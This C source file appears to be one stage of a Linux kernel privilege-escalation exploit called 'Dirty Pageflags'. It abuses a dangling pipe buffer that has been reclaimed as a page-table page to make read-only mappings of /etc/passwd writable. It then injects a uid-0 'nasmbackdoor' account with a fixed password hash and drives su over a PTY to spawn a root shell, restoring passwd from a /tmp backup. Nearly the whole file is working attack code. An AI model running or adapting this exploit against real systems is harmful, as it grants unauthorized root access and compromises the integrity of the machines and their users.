#include "poc.h"

/*
 * Dirty Pageflags stage.
 *
 * The trigger frees a target pipe page while the pipe still references it.
 * Per-wave faults reclaim that page as a PTE page for a read-only mapping of
 * /etc/passwd.  Writing through the dangling pipe buffer flips the R/W bit of
 * entries 1..511, and a pread() probe then overwrites the passwd page cache
 * with a temporary uid-0 user.  A helper forked before the userns transition
 * runs su via a PTY and restores the original /etc/passwd before the shell.
 */

/*
 * Five independent PTE pools.  Each wave owns 2 x 511 file-backed 4K slots at
 * 2MB spacing; the upper PUD/PMD levels are preallocated so post-trigger
 * faults allocate only PTE pages.
 */
static uintptr_t g_dirty_bases[DIRTY_SPRAY_MAX];
int g_dirty_base_count;
int g_dirty_wave_bases = DIRTY_SPRAY_WAVE_BASES;
static int g_dirty_target_fd = -1;
static int g_dirty_payload_fd = -1;
static int g_dirty_wake_pipe[2] = {-1, -1};
static off_t g_dirty_page_off;
#define DIRTY_PAGE_SIZE 4096UL
#define DIRTY_PASSWD_MAX (DIRTY_PAGE_SIZE * 2)
char g_dirty_target_path[PATH_MAX];
char g_dirty_exec_path[PATH_MAX];
char g_dirty_shell_path[PATH_MAX];
static struct dirty_fspray_ctx g_fspray_ctx[MAX_CPUS];
static int g_fspray_started;

static int dirty_target_exec_ok(const char *path)
{
	struct stat st;

	/* Accept only root-owned setuid executable regular files. */
	if (stat(path, &st))
		return -1;
	if (!S_ISREG(st.st_mode) || st.st_uid != 0 ||
	    !(st.st_mode & S_ISUID) || !(st.st_mode & 0111))
		return -1;
	return 0;
}

static void dirty_pick_shell(char *out, size_t outsz)
{
	static const char *const shells[] = {
		"/bin/sh",
		"/run/current-system/sw/bin/sh",
		"/run/current-system/sw/bin/bash",
		"/bin/bash",
		"/usr/bin/bash",
		"/usr/bin/sh",
		NULL
	};

	/* Pick the first executable shell from the candidate list. */
	snprintf(out, outsz, "%s", "/bin/sh");
	for (int i = 0; shells[i]; i++) {
		if (!access(shells[i], X_OK)) {
			snprintf(out, outsz, "%s", shells[i]);
			return;
		}
	}
}

static int dirty_find_su_exec(char *out, size_t outsz)
{
	static const char *const su_paths[] = {
		"/run/wrappers/bin/su", "/run/current-system/sw/bin/su",
		"/usr/bin/su", "/bin/su", NULL
	};

	/* Prefer the standard su locations. */
	for (int i = 0; su_paths[i]; i++) {
		if (dirty_target_exec_ok(su_paths[i]) == 0) {
			snprintf(out, outsz, "%s", su_paths[i]);
			return 0;
		}
	}
	/* Fall back to Nix wrapper su candidates. */
	{
		DIR *d = opendir("/run/wrappers/bin");
		struct dirent *de;

		if (d) {
			while ((de = readdir(d)) != NULL) {
				char cand[PATH_MAX];

				if (de->d_name[0] == '.' ||
				    !strstr(de->d_name, "su"))
					continue;
				snprintf(cand, sizeof(cand),
					 "/run/wrappers/bin/%s", de->d_name);
				if (dirty_target_exec_ok(cand) == 0) {
					snprintf(out, outsz, "%s", cand);
					closedir(d);
					return 0;
				}
			}
			closedir(d);
		}
	}
	return -1;
}

static void dirty_write_all(int fd, const void *buf, size_t len)
{
	const char *p = buf;

	/* Retry EINTR and partial writes until the buffer is consumed. */
	while (len) {
		ssize_t n = write(fd, p, len);

		if (n < 0 && errno == EINTR)
			continue;
		if (n <= 0)
			return;
		p += n;
		len -= (size_t)n;
	}
}

/* Fork su on a fresh PTY, feed the password, and relay both directions. */
static void dirty_run_su_pty(const char *su_path, const char *user,
			     const char *shell_path, const char *password)
{
	int master, slave, unlock = 0, ptn = 0;
	char slave_path[64], cmd[PATH_MAX*2];
	pid_t pid;

	/* Allocate and unlock a fresh PTY pair for su. */
	master = open("/dev/ptmx", O_RDWR | O_NOCTTY);
	if (master < 0)
		_exit(127);
	if (ioctl(master, TIOCSPTLCK, &unlock) ||
	    ioctl(master, TIOCGPTN, &ptn)) {
		close(master);
		_exit(127);
	}
	snprintf(slave_path, sizeof(slave_path), "/dev/pts/%d", ptn);
	slave = open(slave_path, O_RDWR | O_NOCTTY);
	if (slave < 0) {
		close(master);
		_exit(127);
	}
	/* Restore passwd, remove backup, prove uid 0, then start the shell. */
	snprintf(cmd, sizeof(cmd),
		 "cp /tmp/.lpe_passwd_orig /etc/passwd 2>/dev/null || "
		 "cat /tmp/.lpe_passwd_orig > /etc/passwd 2>/dev/null; "
		 "rm -f /tmp/.lpe_passwd_orig; "
		 "echo \"„Bestehet ja das Leben der Welt im Wechsel des Entfaltens und Verschließens, in Ausflug und Rückkehr zu sich selbst, warum nicht auch das Herz des Menschen?“, Hölderlin, Friedrich. Hyperion oder Der Eremit in Griechenland. 1797-1799\"; exec %s -i", shell_path);
	pid = fork();
	if (pid < 0)
		_exit(127);
	if (pid == 0) {
		/* Child uses the PTY as its controlling terminal and execs su. */
		close(master);
		setsid();
		ioctl(slave, TIOCSCTTY, 0);
		dup2(slave, 0);
		dup2(slave, 1);
		dup2(slave, 2);
		if (slave > 2)
			close(slave);
		execl(su_path, su_path, "-c", cmd, user, (char *)NULL);
		_exit(127);
	}
	/* Parent relays PTY output and stdin while watching for the prompt. */
	close(slave);
	{
		int in_eof = 0;
		char acc[128];
		size_t alen = 0;

		for (;;) {
			struct pollfd pfd[2];
			int nf = 1, pr;

			pfd[0].fd = master;
			pfd[0].events = POLLIN;
			if (!in_eof) {
				pfd[1].fd = 0;
				pfd[1].events = POLLIN;
				nf = 2;
			}
			pr = poll(pfd, (nfds_t)nf, -1);
			if (pr < 0) {
				if (errno == EINTR)
					continue;
				break;
			}
			/* Forward PTY output and scan for the password prompt. */
			if (pfd[0].revents & (POLLIN | POLLHUP | POLLERR)) {
				char buf[4096];
				ssize_t n = read(master, buf, sizeof(buf));

				if (n > 0) {
					size_t take = (size_t)n;

					dirty_write_all(1, buf, (size_t)n);
					if (take > sizeof(acc) - 1)
						take = sizeof(acc) - 1;
					if (alen + take > sizeof(acc) - 1) {
						size_t drop = alen + take -
							(sizeof(acc) - 1);
						memmove(acc, acc + drop,
							alen - drop);
						alen -= drop;
					}
					memcpy(acc + alen, buf, take);
					alen += take;
					acc[alen] = 0;
					/* Auto-answer once the prompt appears. */
					if (memmem(acc, alen, "Password", 8) ||
					    memmem(acc, alen, "password", 8)) {
						usleep(20000);
						dirty_write_all(master, password,
								strlen(password));
						dirty_write_all(master, "\n", 1);
						alen = 0;
						acc[0] = 0;
					}
				} else if (n == 0 ||
					   (n < 0 && errno != EINTR &&
					    errno != EAGAIN)) {
					break;
				}
			}
			/* Forward local stdin to su until EOF. */
			if (nf == 2 && (pfd[1].revents & (POLLIN | POLLHUP))) {
				char buf[4096];
				ssize_t n = read(0, buf, sizeof(buf));

				if (n > 0)
					dirty_write_all(master, buf, (size_t)n);
				else
					in_eof = 1;
			}
		}
	}
	/* Reap su and exit the helper. */
	waitpid(pid, NULL, 0);
	_exit(0);
}

/*
 * Select an execute-only setuid su, prepare a temporary root user line for
 * /etc/passwd, back up the original file, and map the file-backed PTE spray.
 */
int prepare_dirty_pageflags_target(void)
{
	static const char *const hashes[] = {
		"$6$lpesalt12345678$rIzdxpxjMddR11/2.qeRovZLrKbRTCuLR0UMee1JVz1LY6TxTQWzzMCsFpXSEKhXrTb6GA.ZooI3XRCw.pz4l0",
		"$1$ab$yzn2JB82fVrk2bzKum0J10",
		"abO8.2D6JrnWA",
		NULL
	};
	char su_path[PATH_MAX], shell_path[4095];
	char line[512];
	unsigned char page[DIRTY_PAGE_SIZE];
	char buf[DIRTY_PASSWD_MAX];
	int fd = -1, payload_fd = -1;
	struct stat st;
	ssize_t rd;
	size_t fsz, line_len = 0, start = 0, chosen = 0, target_off = 0;
	int found = 0;

	/* Find setuid su and a usable shell. */
	if (dirty_find_su_exec(su_path, sizeof(su_path))) {
		log_fail("target: no execute-only setuid su found");
		return -1;
	}
	dirty_pick_shell(shell_path, sizeof(shell_path));
	/* Read the current /etc/passwd into memory. */
	fd = open("/etc/passwd", O_RDONLY | O_CLOEXEC);
	if (fd < 0) {
		log_fail("target: cannot open /etc/passwd: %s",
		     strerror(errno));
		return -1;
	}
	if (fstat(fd, &st) || !S_ISREG(st.st_mode) ||
	    st.st_size <= 0 || st.st_size > (off_t)sizeof(buf)) {
		log_fail("target: unsupported /etc/passwd size");
		goto fail;
	}
	fsz = (size_t)st.st_size;
	rd = pread(fd, buf, fsz, 0);
	if (rd != (ssize_t)fsz)
		goto fail;
	/* Parse line spans and protect root/current-user entries. */
	{
		struct line_span {
			size_t start, end;
			int protect;
		} spans[DIRTY_PASSWD_MAX / 4];
		int nsp = 0;
		uid_t myuid = getuid();

		start = 0;
		while (start < fsz && nsp < (int)(sizeof(spans) / sizeof(spans[0]))) {
			char *nl = memchr(buf + start, '\n', fsz - start);
			size_t end = nl ? (size_t)(nl - buf) + 1 : fsz;
			const char *line = buf + start;
			size_t len = end - start;
			const char *c1 = memchr(line, ':', len);
			const char *c2 = c1 ? memchr(c1 + 1, ':', len - (size_t)(c1 + 1 - line)) : NULL;
			uid_t uid = (uid_t)-1;
			int protect = 0;

			if (line[0] == 'r' && len >= 5 &&
			    !memcmp(line, "root:", 5))
				protect = 1;
			if (c2) {
				char u[32];
				size_t ul = 0;
				const char *p = c2 + 1;

				while (p < buf + end && *p >= '0' && *p <= '9' &&
				       ul + 1 < sizeof(u))
					u[ul++] = *p++;
				u[ul] = 0;
				if (ul)
					uid = (uid_t)strtoul(u, NULL, 10);
				if (uid == myuid && uid != (uid_t)-1)
					protect = 1;
			}
			spans[nsp].start = start;
			spans[nsp].end = end;
			spans[nsp].protect = protect;
			nsp++;
			start = end;
		}
		/* Find the shortest unprotected line run fitting a temp uid-0 user. */
		for (int h = 0; hashes[h] && !found; h++) {
			int ll = snprintf(line, sizeof(line),
					  "nasmbackdoor:%s:0:0:root:/root:%s\n",
					  hashes[h], shell_path);
			int best_i = -1, best_j = -1, best_cnt = 1000000;

			if (ll <= 0 || (size_t)ll > sizeof(line))
				continue;
			line_len = (size_t)ll;
			for (int i = 0; i < nsp; i++) {
				size_t page_base, tot = 0;

				if (spans[i].protect)
					continue;
				page_base = spans[i].start & ~(DIRTY_PAGE_SIZE - 1);
				if (spans[i].end > page_base + DIRTY_PAGE_SIZE)
					continue;
				for (int j = i; j < nsp && !spans[j].protect; j++) {
					if (spans[j].start < page_base ||
					    spans[j].end > page_base + DIRTY_PAGE_SIZE)
						break;
					tot += spans[j].end - spans[j].start;
					if (tot >= line_len) {
						if (j - i + 1 < best_cnt) {
							best_i = i;
							best_j = j;
							best_cnt = j - i + 1;
						}
						break;
					}
				}
			}
			if (best_i >= 0) {
				chosen = spans[best_i].start;
				start = spans[best_j].end;
				target_off = chosen & ~(DIRTY_PAGE_SIZE - 1);
				found = 1;
			}
		}
		if (!found) {
			log_fail("target: no room in /etc/passwd");
			goto fail;
		}
		/* Build the modified target page and blank the replaced span. */
		{
			size_t page_len = fsz - target_off;
			size_t rel = chosen - target_off;
			size_t rel_end = start - target_off;

			if (page_len > DIRTY_PAGE_SIZE)
				page_len = DIRTY_PAGE_SIZE;
			memset(page, 0, sizeof(page));
			memcpy(page, buf + target_off, page_len);
			memset(page + rel, '\n', rel_end - rel);
			memcpy(page + rel, line, line_len);
		}
	}
	/* Keep the original bytes so the root shell can restore /etc/passwd. */
	{
		int bfd = open("/tmp/.lpe_passwd_orig",
			       O_WRONLY | O_CREAT | O_TRUNC, 0600);
		if (bfd >= 0) {
			dirty_write_all(bfd, buf, fsz);
			close(bfd);
		}
	}

	/* Keep the replacement page in a memfd for the writable-PTE probe. */
	payload_fd = (int)syscall(SYS_memfd_create, "dirty-pageflags", 1);
	if (payload_fd < 0)
		goto fail;
	if (pwrite(payload_fd, page, sizeof(page), 0) != (ssize_t)sizeof(page))
		goto fail;
	if (g_dirty_payload_fd >= 0)
		close(g_dirty_payload_fd);
	if (g_dirty_target_fd >= 0)
		close(g_dirty_target_fd);
	/* Publish descriptors and paths used by the reclaim stage. */
	g_dirty_payload_fd = payload_fd;
	g_dirty_target_fd = fd;
	g_dirty_page_off = (off_t)target_off;
	snprintf(g_dirty_target_path, sizeof(g_dirty_target_path), "/etc/passwd");
	snprintf(g_dirty_exec_path, sizeof(g_dirty_exec_path), "%s", su_path);
	snprintf(g_dirty_shell_path, sizeof(g_dirty_shell_path), "%s", shell_path);
	log_ok("target config: su=%s shell=%s passwd_len=%zu page_offset=%zu line_offset=%zu line_len=%zu",
	       su_path, shell_path, fsz, target_off, chosen, line_len);

	/* Preallocate PUD/PMD levels; j=1..511 stay untouched until a wave runs. */
	{
		uintptr_t slot = (uintptr_t)DIRTY_SPRAY_SLOT << 39;

		for (int w = 0; w < DIRTY_SPRAY_WAVES; w++) {
			/* Touch one page per PUD to allocate upper page-table levels. */
			for (int u = 0; u < DIRTY_SPRAY_PUDS; u++) {
				int pud = w * DIRTY_SPRAY_PUDS + u;
				uintptr_t addr = slot +
					((uintptr_t)pud << 30);
				void *m = mmap((void *)addr, DIRTY_PAGE_SIZE, PROT_READ,
					       MAP_SHARED | MAP_FIXED, fd,
					       g_dirty_page_off);
				volatile unsigned char v;

				if (m != (void *)addr) {
					log_fail("target: mmap failed at %p: %s",
					     (void *)addr, strerror(errno));
					goto fail;
				}
				v = *(volatile unsigned char *)addr;
				(void)v;
			}
			/* Map every 2MB PMD slot; each wave faults these later. */
			for (int u = 0; u < DIRTY_SPRAY_PUDS; u++) {
				int pud = w * DIRTY_SPRAY_PUDS + u;
				for (int j = 1; j < DIRTY_SPRAY_PMDS; j++) {
					uintptr_t addr = slot +
						((uintptr_t)pud << 30) +
						((uintptr_t)j << 21);
					void *m = mmap((void *)addr, DIRTY_PAGE_SIZE,
						       PROT_READ,
						       MAP_SHARED | MAP_FIXED,
						       fd, g_dirty_page_off);

					if (m != (void *)addr) {
						log_fail("target: mmap failed at %p: %s",
						     (void *)addr, strerror(errno));
						goto fail;
					}
					g_dirty_bases[g_dirty_base_count++] = addr;
				}
			}
		}
	}

	/* Helper stays in init_user_ns and waits for the target to be patched. */
	if (pipe2(g_dirty_wake_pipe, O_CLOEXEC)) {
		log_fail("target: pipe failed: %s",
		     strerror(errno));
		goto fail;
	}
	{
		/* Fork the su helper while still in the initial user namespace. */
		pid_t pid = fork();

		if (pid < 0) {
			log_fail("target: fork failed: %s",
			     strerror(errno));
			goto fail;
		}
		if (pid == 0) {
			char c;

			close(g_dirty_wake_pipe[1]);
			/* Wait for the passwd page to be overwritten before su. */
			if (read(g_dirty_wake_pipe[0], &c, 1) == 1) {
				close(g_dirty_wake_pipe[0]);
				dirty_run_su_pty(g_dirty_exec_path,
						 "nasmbackdoor",
						 g_dirty_shell_path, "lpe");
			}
			_exit(127);
		}
		/* Parent keeps only the write end to wake the helper. */
		close(g_dirty_wake_pipe[0]);
		g_dirty_wake_pipe[0] = -1;
	}
	return 0;

fail:
	/* Release descriptors and partial targets on setup failure. */
	g_dirty_base_count = 0;
	if (g_dirty_wake_pipe[0] >= 0) {
		close(g_dirty_wake_pipe[0]);
		g_dirty_wake_pipe[0] = -1;
	}
	if (g_dirty_wake_pipe[1] >= 0) {
		close(g_dirty_wake_pipe[1]);
		g_dirty_wake_pipe[1] = -1;
	}
	if (g_dirty_payload_fd >= 0) {
		close(g_dirty_payload_fd);
		g_dirty_payload_fd = -1;
	}
	if (g_dirty_target_fd >= 0) {
		close(g_dirty_target_fd);
		g_dirty_target_fd = -1;
	}
	return -1;
}

/* Append bytes through the dangling pipe; partial writes are accepted. */
static ssize_t append_pipe_write(int fd, const void *buf, size_t len)
{
	const uint8_t *b = buf;
	size_t off = 0;
	while (off < len) {
		ssize_t wn = write(fd, b + off, len - off);
		if (wn <= 0)
			break;
		off += (size_t)wn;
	}
	return (ssize_t)off;
}

/* Fault this CPU's slice of the current wave's file PTE pool. */
static void *dirty_fspray_thread(void *arg)
{
	struct dirty_fspray_ctx *f = arg;

	/* Pin the worker and mark it ready for this wave. */
	pin_cpu(cpu_for_role(f->role));
	__atomic_store_n(&f->ready, 1, __ATOMIC_RELEASE);
	/* Sleep on a futex until the wave trigger releases the workers. */
	while (!__atomic_load_n(&f->go, __ATOMIC_ACQUIRE)) {
		int v = 0;
		syscall(SYS_futex, (int *)&f->go, FUTEX_WAIT_PRIVATE, v,
			NULL, NULL, 0);
	}
	/* Fault this CPU's strided share of the wave's file mappings. */
	for (int i = f->start + f->role; i < f->end; i += f->stride) {
		volatile unsigned char v =
			*(volatile unsigned char *)g_dirty_bases[i];
		__asm__ __volatile__("" : : "r"(v) : "memory");
		if (i + f->stride < f->end)
			scaled_sleep_us(100);
	}
	/* Mark the worker finished. */
	__atomic_store_n(&f->done, 1, __ATOMIC_RELEASE);
	return NULL;
}

/* Spawn one PTE-fault worker per CPU for the slice assigned to this wave. */
int dirty_fspray_start(int nslots, int wave)
{
	int start, end;

	/* Cap workers and compute this wave's slot range. */
	if (g_dirty_base_count <= 0)
		return 0;
	if (nslots > MAX_CPUS)
		nslots = MAX_CPUS;
	start = wave * g_dirty_wave_bases;
	end = start + g_dirty_wave_bases;
	if (end > g_dirty_base_count)
		end = g_dirty_base_count;
	if (start >= end)
		return 0;
	/* Spawn one PTE-faulting worker per CPU. */
	for (int c = 0; c < nslots; c++) {
		struct dirty_fspray_ctx *f = &g_fspray_ctx[c];

		f->role = c;
		f->stride = nslots;
		f->start = start;
		f->end = end;
		f->ready = f->go = f->done = 0;
		if (pthread_create(&f->thread, NULL, dirty_fspray_thread, f))
			return -1;
		g_fspray_started++;
	}
	/* Wait until every worker is armed before starting the trigger. */
	for (int c = 0; c < nslots; c++)
		while (!__atomic_load_n(&g_fspray_ctx[c].ready, __ATOMIC_ACQUIRE))
			sched_yield();
	log_step("reclaim: PTE fault pool %d: %d pages [%p..%p] on %d CPUs",
		 wave, end - start, (void *)g_dirty_bases[start],
		 (void *)(g_dirty_bases[end - 1] + (512ULL << 12)), nslots);
	return 0;
}

void dirty_fspray_wake_join(int nslots)
{
	if (!g_fspray_started)
		return;
	/* Wake all wave workers and join them. */
	for (int c = 0; c < nslots && c < MAX_CPUS; c++) {
		struct dirty_fspray_ctx *f = &g_fspray_ctx[c];

		__atomic_store_n(&f->go, 1, __ATOMIC_RELEASE);
		syscall(SYS_futex, (int *)&f->go, FUTEX_WAKE_PRIVATE, 1,
			NULL, NULL, 0);
	}
	/* Reap workers and allow the next wave to start cleanly. */
	for (int c = 0; c < nslots && c < MAX_CPUS; c++)
		pthread_join(g_fspray_ctx[c].thread, NULL);
	g_fspray_started = 0;
}

/*
 * Scan the target pipes for one reclaimed as a PTE page.  A matching entry has
 * P/U/NX set and R/W clear; its PFN is reused to make entries 1..511 writable,
 * then a file-page probe is attempted with pread() to avoid faulting on bad
 * PTEs.
 */
int try_dirty_pageflags(int *tp_r, int *tp_w,
			       unsigned int frag_count, int chk_r, int chk_w,
			       int wave)
{
	uint64_t tmpl = 0;
	int found = -1;
	uint64_t ents[511];
	int base_start, base_end;

	/* Validate state and compute this wave's mapping range. */
	if (g_dirty_base_count <= 0 || g_dirty_payload_fd < 0)
		return 0;
	base_start = wave * g_dirty_wave_bases;
	base_end = base_start + g_dirty_wave_bases;
	if (base_end > g_dirty_base_count)
		base_end = g_dirty_base_count;
	if (base_start >= base_end)
		return 0;
	unsigned int free_cnt = 0, changed_cnt = 0;

	/* Find a dangling pipe whose buffer now holds a PTE page. */
	for (unsigned int i = 0; i < frag_count; i++) {
		uint64_t val = 0;

		/* Copy 8 bytes through the check pipe and look for a changed value. */
		if (tee(tp_r[i], chk_w, 8, 0) != 8) {
			free_cnt++;
			continue;
		}
		if (read(chk_r, &val, 8) != 8)
			continue;
		if (val == 0x1111111111111111ULL + i)
			continue;
		changed_cnt++;
		/* Match read-only user file PTE: P/U/NX set, R/W clear, PFN present. */
		if ((val & 5ULL) != 5ULL || (val & 2ULL) ||
		    !(val & (1ULL << 63)))
			continue;
		if (((val >> 12) & 0xffffffffffULL) == 0)
			continue;
		tmpl = val;
		found = (int)i;
		break;
	}
	if (found < 0) {
		log_step("reclaim: no file PTE captured (free=%u changed=%u)",
			 free_cnt, changed_cnt);
		return 0;
	}
	log_ok("reclaim: pipe[%d] -> PTE page: raw=%#018llx pfn=%#llx P=%d R/W=%d U=%d NX=%d (free=%u changed=%u)",
	       found, (unsigned long long)tmpl,
	       (unsigned long long)((tmpl >> 12) & 0xffffffffffULL),
	       (int)(tmpl & 1ULL), (int)((tmpl >> 1) & 1ULL),
	       (int)((tmpl >> 2) & 1ULL), (int)((tmpl >> 63) & 1ULL),
	       free_cnt, changed_cnt);
	/* Build 511 writable entries from the captured PTE template. */
	for (int k = 0; k < 511; k++)
		ents[k] = tmpl | 2ULL;
	/* Write the forged entries through the dangling pipe buffer. */
	if (append_pipe_write(tp_w[found], ents, sizeof(ents)) !=
	    (ssize_t)sizeof(ents)) {
		log_fail("reclaim: PTE write failed");
		return 0;
	}
	log_step("reclaim: PTE rewrite: 511 entries = %#018llx",
		 (unsigned long long)(tmpl | 2ULL));
	/* Probe candidate file mappings for a now-writable PTE. */
	log_step("reclaim: probing file mappings");
	for (int i = base_start; i < base_end; i++) {
		uintptr_t b = g_dirty_bases[i];

		for (int k = 1; k < 512; k++) {
			/* Probe with pread so non-writable PTEs return EFAULT, not SIGSEGV. */
			void *va = (void *)(b + ((uintptr_t)k << 12));
			ssize_t n = pread(g_dirty_payload_fd, va, 4096, 0);

			if (n != 4096)
				continue;
			log_ok("target page overwritten: va=%p pool=%d/%d entry=%d wave=%d",
			       va, i - base_start, base_end - base_start,
			       k, wave);
			/* Wake the pre-userns su helper and keep the mapping alive. */
			if (g_dirty_wake_pipe[1] >= 0) {
				if (write(g_dirty_wake_pipe[1], "R", 1) == 1)
					log_ok("root shell ready (user=nasmbackdoor su=%s)",
					       g_dirty_exec_path);
				close(g_dirty_wake_pipe[1]);
				g_dirty_wake_pipe[1] = -1;
			}
			log_step("holding process alive (pid=%d)", getpid());
			signal(SIGTERM, SIG_IGN);
			signal(SIGHUP, SIG_IGN);
			signal(SIGINT, SIG_IGN);
			signal(SIGQUIT, SIG_IGN);
			signal(SIGPIPE, SIG_IGN);
			for (;;)
				pause();
		}
	}
	log_fail("reclaim: file write probe failed (pool=%d..%d)",
		 base_start, base_end - 1);
	return 0;
}
